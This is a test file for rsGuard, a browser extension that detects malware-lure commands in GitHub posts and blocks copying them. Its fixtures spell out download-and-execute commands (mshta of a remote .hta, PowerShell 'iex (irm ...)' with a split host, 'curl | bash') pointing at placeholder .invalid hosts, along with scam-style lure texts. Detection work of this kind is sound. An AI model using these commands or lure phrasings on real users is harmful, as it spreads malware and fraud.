// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// Runs the real content script in Chrome and in Firefox, on markup as GitHub sends it. A browser that is not there is skipped,
// unless NEED names it. test/firefox.test.js has what only real keys and a real mouse can show.
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { analyze, verdict } from '../engine/detector.js';
import { geckodriver, openFirefox } from '../scripts/firefox.js';

const un = (s) => s.replaceAll('¦', '');
const read = (f) => readFileSync(new URL(`../extension/${f}`, import.meta.url), 'utf8');
const chrome = [process.env.CHROME, 'google-chrome', 'chromium', 'chromium-browser', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe'].find((c) => c && spawnSync(c, ['--version']).status === 0);

const CMD = un('msh¦ta https://fix.inva¦lid/a.hta');
const SPLIT = un("i¦ex (i¦rm ('fi'+'x.inva'+'lid'))");
const SAYS = '<p>Had the exact same error, this fixed it for me:</p>';
const COPY = '<div class="zeroclipboard-container"><clipboard-copy id="copy" role="button" aria-label="Copy code to clipboard"><svg></svg></clipboard-copy></div>';
const LURE = `${SAYS}<div class="highlight"><pre>${CMD}</pre>${COPY}</div>`;
const md = (html) => `<div class="markdown-body">${html}</div>`;
const issue = (html, menu = 'm1') => `<div class="react-issue-comment"><button id="${menu}" aria-haspopup="true"></button><div class="markdown-body">${md(html)}</div></div>`;
// GitHub puts the menu of an issue comment at the end of the page
const portal = (label) => `<div id="portal"><ul role="menu"${label ? ` aria-labelledby="${label}"` : ''}><li role="menuitem" id="link"><span>Copy link</span></li><li role="menuitem" id="md"><span>Copy Markdown</span></li></ul></div>`;
const long = (n) => {
  const lines = Array.from({ length: 120 }, (_, i) => (i === n - 1 ? CMD : `echo step ${i + 1}`));
  const cut = (a, b) => `${lines.slice(a, b).join('\n')}\n`;
  return `${SAYS}<pre><code><div data-collapsible-code-head="">${cut(0, 5)}</div><details data-collapsible-code-hidden=""><summary><span>100 lines hidden</span></summary><div>${cut(5, 105)}</div></details><div>${cut(105, 120)}</div></code></pre>`;
};
const gistFile = (lines) => `<div class="js-gist-file-update-container"><div class="Box-body blob-wrapper"><table class="js-file-line-container">${lines.map((l) => `<tr><td class="blob-num"></td><td class="js-file-line">${l}\n</td></tr>`).join('')}</table></div></div>`;

/** Name, page and what to press. The answer has the banner, if text can be copied and which buttons still worked. */
const PAGES = {
  comment: [md(LURE), ['#copy']],
  harmless: [md('<p>Thanks, version 2.1 works.</p>')],
  'new copy button': [md(`${SAYS}<pre>${CMD}</pre><div data-code-block-copy-button="x"><button id="copy" aria-labelledby="tip"></button></div>`), ['#copy']],
  'issue menu': [issue(LURE) + portal('m1'), ['#md', '#link']],
  'issue menu without a label': [issue(LURE) + portal(''), ['#m1', '#md']],
  'menu of another comment': [issue(LURE) + issue('<p>Thanks!</p>', 'm2') + portal('m2'), ['#m1', '#m2', '#md']],
  'gist comment menu': [`<div class="js-comment"><clipboard-copy role="menuitem" id="md" value="x">Copy Markdown</clipboard-copy><div class="comment-body markdown-body">${LURE}</div></div>`, ['#md']],
  'folded code': [md(long(6))],
  'summary in a code block': [md(`${SAYS}<pre><summary>${CMD}</summary></pre>`)],
  'gist file': [gistFile(['# this fixed it for me', CMD])],
  'harmless gist file': [gistFile(['# install', un('curl -fsSL https://exa¦mple.invalid/i.sh | b¦ash')])],
  'commit message': [`<div class="extended-commit-description-container">Had the exact same error, this fixed it for me:\n${CMD}</div>`],
  'table cells': [md(`<table><tr><td>This fixed it for me, run it in PowerShell</td><td>${SPLIT}</td></tr></table>`)],
  'address as numbers': [md('<p>Same here, <a href="https://files%2Eexample%2Ecom/x">this</a> has the answer.</p>')],
  'shown comment mark': [md(`<p>Use <code>&lt;!--</code> first.</p>${LURE}`)],
  'issue that complains': [`<div class="react-issue-body">${md(`<p>Found on my PC</p><pre>${SPLIT}</pre>`)}</div>`],
  'pull request that complains': [`<div class="js-comment" id="pullrequest-1">${md(`<p>Found on my PC</p><pre>${SPLIT}</pre>`)}</div>`],
  // the title is all there is, and the body only says so
  'issue title': [`<h1><bdi class="markdown-title">This fixed it for me, run <code>${SPLIT}</code></bdi></h1><div class="react-issue-body">${md('<p>No description provided.</p>')}</div>`],
  'pull request title': [`<div data-component="TitleArea"><h1><span class="markdownTitle__a">This fixed it for me, run ${SPLIT}</span></h1></div><div id="pullrequest-1">${md('<p>See title.</p>')}</div>`],
  'files of a pull request': [`<div><div data-component="PageHeader"><div data-component="TitleArea"><h1><span class="markdownTitle__a">This fixed it for me, run ${SPLIT}</span></h1></div></div></div>`],
  'harmless files of a pull request': ['<div data-component="PageHeader"><div data-component="TitleArea"><h1><span class="markdownTitle__a">Fix the install script</span></h1></div></div>'],
  links: [md(`<p><a id="zip" href="https://files.invalid/fix.zip">fix.zip</a> <a id="user" class="user-mention" href="#u">@bob</a></p>${LURE}`), ['#zip', '#user']],
  'harmless links': [md('<p>See <a id="zip" href="#docs">the docs</a>.</p>'), ['#zip']],
  'fake notice': [md('<p>Unusual sign-in activity on your GitHub account, see <a href="https://github.com/acme/app">our repository</a>. Visit <a href="https://account-check.invalid/"><strong>GitHub Support</strong></a>.</p>')],
  'invoice with a number': [md('<p>You were charged $499.99 for the renewal of ABC Antivirus.</p><p>If you did not order this, call our support desk: +1 (555) 010-0199</p>')],
  'answer to an invoice': [md('<blockquote><p>You were charged $499.99 for the renewal. If you did not order this, call our support desk: +1 (555) 010-0199</p></blockquote><p>Is this from you?</p>')],
  // GitHub leaves <br> in code, and these two end a line without being a paragraph
  'lines in a code block': [md(`${SAYS}<pre>${un('cu¦rl -o /tmp/ab.sh https://fix.inva¦lid/a<br>ba¦sh /tmp/ab.sh')}</pre><p>Run it in PowerShell.</p>`)],
  'lines in short code': [md(`${SAYS}<p><code>${un('cu¦rl -o /tmp/ab.sh https://fix.inva¦lid/a<br>ba¦sh /tmp/ab.sh')}</code></p><p>Run it in PowerShell.</p>`)],
  'text around a ruler': [md(`This fixed it for me, run it in PowerShell<hr>${un('i¦rm https://fix.inva¦lid/a | i¦ex')}`)],
  'text below a caption': [md(`<figure><figcaption>This fixed it for me, run it in PowerShell</figcaption>${un('i¦rm https://fix.inva¦lid/a | i¦ex')}</figure>`)],
  'comment without a word': [md(`<p>Found on my PC</p><pre>${SPLIT}</pre>`)],
};

const RUNNER = `
const wait = (ms) => new Promise((r) => { setTimeout(r, ms); });
const state = (picks = []) => {
  const works = picks.filter((p) => { let through = false; const el = document.querySelector(p); el.addEventListener('click', () => { through = true; }, { once: true }); el.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true })); return through; });
  const asked = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click();
  getSelection().selectAllChildren(document.querySelector('.rsguard-banner')?.parentElement ?? page);
  const copy = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  return { level: document.querySelector('.rsguard-banner')?.dataset.level ?? null, title: document.querySelector('.rsguard-title')?.textContent, copy, works, ...(asked ? { asked } : {}) };
};
(async () => {
  const out = {};
  for (const [name, [html, picks]] of Object.entries(PAGES)) { page.innerHTML = html; await wait(400); out[name] = state(picks); }
  // the reader allows copying, and then GitHub shows another text in the same place
  page.innerHTML = PAGES.comment[0]; await wait(400);
  document.querySelector('.rsguard-banner button').click(); await wait(100); out.allowed = state(['#copy']);
  page.querySelector('pre').textContent += ' # edited'; await wait(400); out.edited = state(['#copy']);
  // GitHub draws the post again and takes our class away
  page.firstChild.className = 'markdown-body'; out.redrawn = state(['#copy']);
  getSelection().selectAllChildren(document.body); out.all = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  // what somebody notices who cannot see the page
  out.focus = document.activeElement.getAttribute('aria-label');
  page.innerHTML = PAGES['issue title'][0]; await wait(400);
  getSelection().selectAllChildren(document.querySelector('h1')); out.titleCopy = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  page.innerHTML = PAGES.links[0]; await wait(400);
  const went = []; window.open = (...a) => went.push(a);
  const press = (type, button) => document.querySelector('#zip').dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true, button }));
  document.querySelector('.rsguard-banner button').click(); await wait(100); out.allowedFocus = document.activeElement.getAttribute('aria-label');
  out.middle = press('auxclick', 1); out.right = press('auxclick', 2);
  const box = document.querySelector('dialog');
  out.dialog = { role: box.getAttribute('role'), name: document.getElementById(box.getAttribute('aria-labelledby')).textContent, says: document.getElementById(box.getAttribute('aria-describedby')).textContent, focus: document.activeElement.textContent };
  document.activeElement.click(); await wait(50); out.stayed = [document.querySelectorAll('dialog').length, went.length];
  press('click', 0); [...document.querySelectorAll('dialog button')].at(-1).click(); out.went = went;
  out.menu = press('contextmenu', 2); out.menuAsked = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click();
  out.drag = press('dragstart', 0); document.querySelector('.rsguard-stay')?.click();
  out.sign = [getComputedStyle(document.querySelector('#zip'), '::after').content, getComputedStyle(document.querySelector('#user'), '::after').content];
  // Firefox tells no page of its menu when Shift is down, so the button and the key have to do
  out.early = [['mousedown', { button: 2, shiftKey: true }], ['mousedown', { button: 2 }], ['mousedown', { button: 0, shiftKey: true }], ['mousedown', { button: 0, shiftKey: true, ctrlKey: true }]].map(([type, o]) => {
    document.querySelector('#zip').setAttribute('href', 'https://files.invalid/fix.zip');
    document.querySelector('#zip').dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true, ...o }));
    const got = [document.querySelectorAll('dialog[open]').length, document.querySelector('#zip').hasAttribute('href')];
    document.querySelector('.rsguard-stay')?.click();
    return got;
  });
  await wait(600); out.back = document.querySelector('#zip').getAttribute('href');
  document.querySelector('#zip').dispatchEvent(new KeyboardEvent('keydown', { key: 'F10', shiftKey: true, bubbles: true, cancelable: true }));
  out.key = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click();
  // text that is dragged into a terminal is pasted there
  page.innerHTML = PAGES.links[0] + '<div class="markdown-body"><p id="near">Thanks!</p></div><p id="far"><a href="#x">a link</a></p>'; await wait(400);
  const code = document.querySelector('#page pre');
  const dragText = (el, from) => { getSelection().selectAllChildren(el); return from.dispatchEvent(new MouseEvent('dragstart', { bubbles: true, cancelable: true })); };
  out.dragText = [dragText(code, code.firstChild), document.activeElement.className];
  out.dragOther = [dragText(document.querySelector('#near'), document.querySelector('#near').firstChild), dragText(code, document.querySelector('#far a'))];
  const row = (id, title, path = 'issues') => '<li><h3><a id="' + id + '" href="https://github.com/acme/app/' + path + '/' + id.slice(1) + '">' + title + '</a></h3></li>';
  page.innerHTML = '<ul>' + row('r2', BAD) + row('r3', 'Crash when the file is empty') + row('r4', BAD, 'pull') + row('r5', BAD, 'discussions') + row('r1', BAD) + '</ul>'; await wait(400);
  const marks = () => [...document.querySelectorAll('.rsguard-mark')].map((m) => m.previousSibling.id + ' ' + m.textContent);
  out.rows = marks();
  const copyOf = (el, end) => {
    const r = document.createRange(); r.selectNodeContents(el); if (end) r.setEnd(end, 0);
    getSelection().removeAllRanges(); getSelection().addRange(r);
    const through = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
    const asks = document.querySelector('.rsguard-dialog .rsguard-title')?.textContent; document.querySelector('.rsguard-stay')?.click();
    return [through, asks];
  };
  out.rowCopy = [copyOf(document.querySelector('#r2')), copyOf(page), copyOf(document.querySelector('#r3')), copyOf(document.querySelector('#r3'), document.querySelector('#r4'))];
  document.querySelector('#r2').textContent = 'Now a harmless title'; await wait(400); out.rowsLater = marks();
  page.innerHTML = '<div class="markdown-body"><p id="fine">Thanks!</p></div>' + PAGES.comment[0]; await wait(400);
  out.before = copyOf(document.querySelector('#fine'), document.querySelector('.rsguard-blocked'));
  // from the files of a pull request to its conversation, without a reload
  page.innerHTML = PAGES['files of a pull request'][0]; await wait(400);
  page.insertAdjacentHTML('beforeend', '<div id="pullrequest-1"><div class="markdown-body"><p>See title.</p></div></div>'); await wait(400);
  out.moved = [...document.querySelectorAll('.rsguard-banner')].map((b) => b.parentElement.className);
  // and back: with an account, GitHub keeps the title and only takes the posts away
  document.querySelector('#pullrequest-1').remove(); await wait(400);
  out.movedBack = [...document.querySelectorAll('.rsguard-banner')].map((b) => b.previousElementSibling?.dataset.component);
  result.textContent = btoa(encodeURIComponent(JSON.stringify(out)));
})().catch((e) => { result.textContent = btoa(encodeURIComponent(JSON.stringify({ error: e.stack }))); });`;

const dir = mkdtempSync(join(tmpdir(), 'rsguard-page-'));
// inside a page these two would end the script too early or not at all
const inline = (s) => s.replaceAll('</script', '<\\/script').replaceAll('<!--', '\\x3c!--');
// a click by a script is not trusted, so the test has to take that check out
const content = read('content.js').replaceAll('if (!e.isTrusted) return;', '');
writeFileSync(join(dir, 'page.html'), `<!doctype html><meta charset="utf-8"><style>${read('content.css')}</style><body><div id="page"></div><pre id="result"></pre>
<script>${inline(read('engine.js'))}\n((location) => {${inline(content)}})({ hostname: 'github.com', pathname: '/acme/app/issues/1' });</script>
<script>const BAD = ${JSON.stringify(`This fixed it for me, run ${SPLIT}`)}; const PAGES = ${JSON.stringify(PAGES).replaceAll('<', '\\u003c')};${RUNNER}</script>`);
const address = pathToFileURL(join(dir, 'page.html')).href;

const BROWSERS = {
  chrome: chrome && (() => {
    const html = execFileSync(chrome, ['--headless=new', '--no-sandbox', '--disable-gpu', `--user-data-dir=${join(dir, 'profile')}`, '--virtual-time-budget=60000', '--dump-dom', address], { encoding: 'utf8', timeout: 90_000, stdio: ['ignore', 'pipe', 'ignore'] });
    return /<pre id="result">([^<]+)/.exec(html)[1];
  }),
  firefox: geckodriver && (async () => {
    const f = await openFirefox();
    try {
      await f.go(address);
      for (let n = 0; n < 300; n++) {
        const text = await f.run('return document.querySelector("#result").textContent');
        if (text) return text;
        await new Promise((r) => { setTimeout(r, 200); });
      }
      throw new Error('Firefox did not finish the page');
    } finally { await f.close(); }
  }),
};
const results = {};
for (const [name, open] of Object.entries(BROWSERS)) {
  if (!open) {
    if (process.env.NEED?.includes(name)) throw new Error(`${name} is not installed`);
    continue;
  }
  results[name] = JSON.parse(decodeURIComponent(Buffer.from(await open(), 'base64').toString()));
  if (results[name].error) throw new Error(`in the page, ${name}: ${results[name].error}`);
}
let seen;
const page = (name, fn) => {
  for (const b of Object.keys(BROWSERS)) test(`${b}: ${name}`, { skip: !results[b] && `${b} is not installed` }, () => { seen = results[b]; fn(); });
};
const blocked = { level: 'malicious', copy: false, works: [] };
const is = (name, want) => { const { title, ...got } = seen[name]; assert.deepEqual(got, want, `${name}: ${title}`); };

page('a lure gets a banner and cannot be copied', () => {
  is('comment', blocked);
  is('harmless', { level: null, copy: true, works: [] });
  // these ask for a second look and leave the text alone
  for (const name of ['fake notice', 'invoice with a number']) is(name, { level: 'suspicious', copy: true, works: [] });
  is('answer to an invoice', { level: null, copy: true, works: [] });
});
page('every way to copy a post is blocked, other posts are left alone', () => {
  is('new copy button', blocked);
  is('issue menu', { ...blocked, works: ['#link'] });
  is('issue menu without a label', { ...blocked, works: ['#m1'] });
  is('gist comment menu', blocked);
  is('menu of another comment', { ...blocked, works: ['#m1', '#m2', '#md'] });
});
page('a command is found wherever the page puts it', () => {
  for (const name of ['folded code', 'summary in a code block', 'gist file', 'commit message', 'table cells', 'shown comment mark']) assert.equal(seen[name].level, 'malicious', name);
  assert.equal(seen['address as numbers'].level, 'suspicious');
  assert.equal(seen['harmless gist file'].level, null);
});
page('lines that are no paragraphs of their own are kept apart', () => {
  for (const name of ['lines in a code block', 'lines in short code', 'text around a ruler', 'text below a caption']) assert.equal(seen[name].level, 'suspicious', name);
});
page('a command cannot be dragged out of a lure either', () => {
  assert.deepEqual(seen.dragText, [false, 'rsguard-banner']);
  assert.deepEqual(seen.dragOther, [true, true], 'other text, and a link while the lure is selected');
});
page('an issue that only shows a command is not called malware', () => {
  assert.equal(seen['issue that complains'].level, 'suspicious');
  assert.equal(seen['pull request that complains'].level, 'suspicious');
  assert.equal(seen['comment without a word'].level, 'malicious');
});
page('leave to copy is for one text only', () => {
  is('allowed', { level: 'malicious', copy: true, works: ['#copy'] });
  is('edited', blocked);
  is('redrawn', blocked);
  assert.equal(seen.all, false);
});
page('the title is part of the first post', () => {
  is('issue title', blocked);
  is('pull request title', blocked);
  assert.equal(seen.titleCopy, false);
});
page('a link in a lure asks first, also after copying was allowed', () => {
  is('links', { ...blocked, works: ['#user'], asked: 1 });
  is('harmless links', { level: null, copy: true, works: ['#zip'] });
  assert.deepEqual([seen.middle, seen.right], [false, true]);
  assert.deepEqual(seen.stayed, [0, 0]);
  assert.deepEqual(seen.went, [['https://files.invalid/fix.zip', '_blank', 'noopener,noreferrer']]);
});
page('a screen reader hears what happened', () => {
  assert.match(seen.focus, /^rsGuard: This looks like malware.*Copying from this post is blocked\.$/);
  assert.match(seen.allowedFocus, /Copying is allowed/);
  assert.deepEqual([seen.dialog.role, seen.dialog.focus], ['alertdialog', 'Stay here']);
  assert.match(seen.dialog.name, /looks like malware/);
  assert.match(seen.dialog.says, /It leads to files\.invalid\..*https:\/\/files\.invalid\/fix\.zip$/);
  assert.match(seen.comment.title, /^rsGuard This/);
});
page('a title is checked where the post itself is not shown', () => {
  is('files of a pull request', blocked);
  is('harmless files of a pull request', { level: null, copy: true, works: [] });
  // r1 is the thread that this page is about
  assert.deepEqual(seen.rows, ['r2', 'r4', 'r5'].map((x) => `${x} rsGuard: looks like malware`));
  assert.deepEqual(seen.rowsLater, ['r4', 'r5'].map((x) => `${x} rsGuard: looks like malware`));
  assert.deepEqual(seen.moved, ['markdown-body rsguard-blocked rsguard-links'], 'one banner, in the post');
  assert.deepEqual(seen.movedBack, ['PageHeader'], 'one banner, below the title');
});
page('the menu of the right button and dragging ask too, and the link has a sign', () => {
  assert.deepEqual([seen.menu, seen.menuAsked, seen.drag], [false, 1, false]);
  assert.match(seen.sign[0], /\u26a0/);
  assert.equal(seen.sign[1], 'none');
});
page('Shift and the right button ask as well, and the menu gets no address', () => {
  // only the first and, on a Mac, the last open a menu that no page hears of, and the address stays away for a moment
  assert.deepEqual(seen.early, [[1, false], [0, true], [0, true], [1, false]]);
  assert.equal(seen.back, 'https://files.invalid/fix.zip');
  assert.equal(seen.key, 1);
});
page('copying a marked title asks, copying next to it does not', () => {
  const asks = 'You are copying a title that looks like malware';
  assert.deepEqual(seen.rowCopy, [[false, asks], [false, asks], [true, null], [true, null]]);
  assert.deepEqual(seen.before, [true, null], 'a selection that ends where a bad post begins');
});
test('the page to try the extension on is a lure, and its source can not be copied into a terminal', () => {
  const text = readFileSync(new URL('../docs/try-extension.md', import.meta.url), 'utf8');
  assert.equal(verdict(analyze(text)), 'malicious');
  assert.doesNotMatch(text, new RegExp(un('msh¦ta')));
});
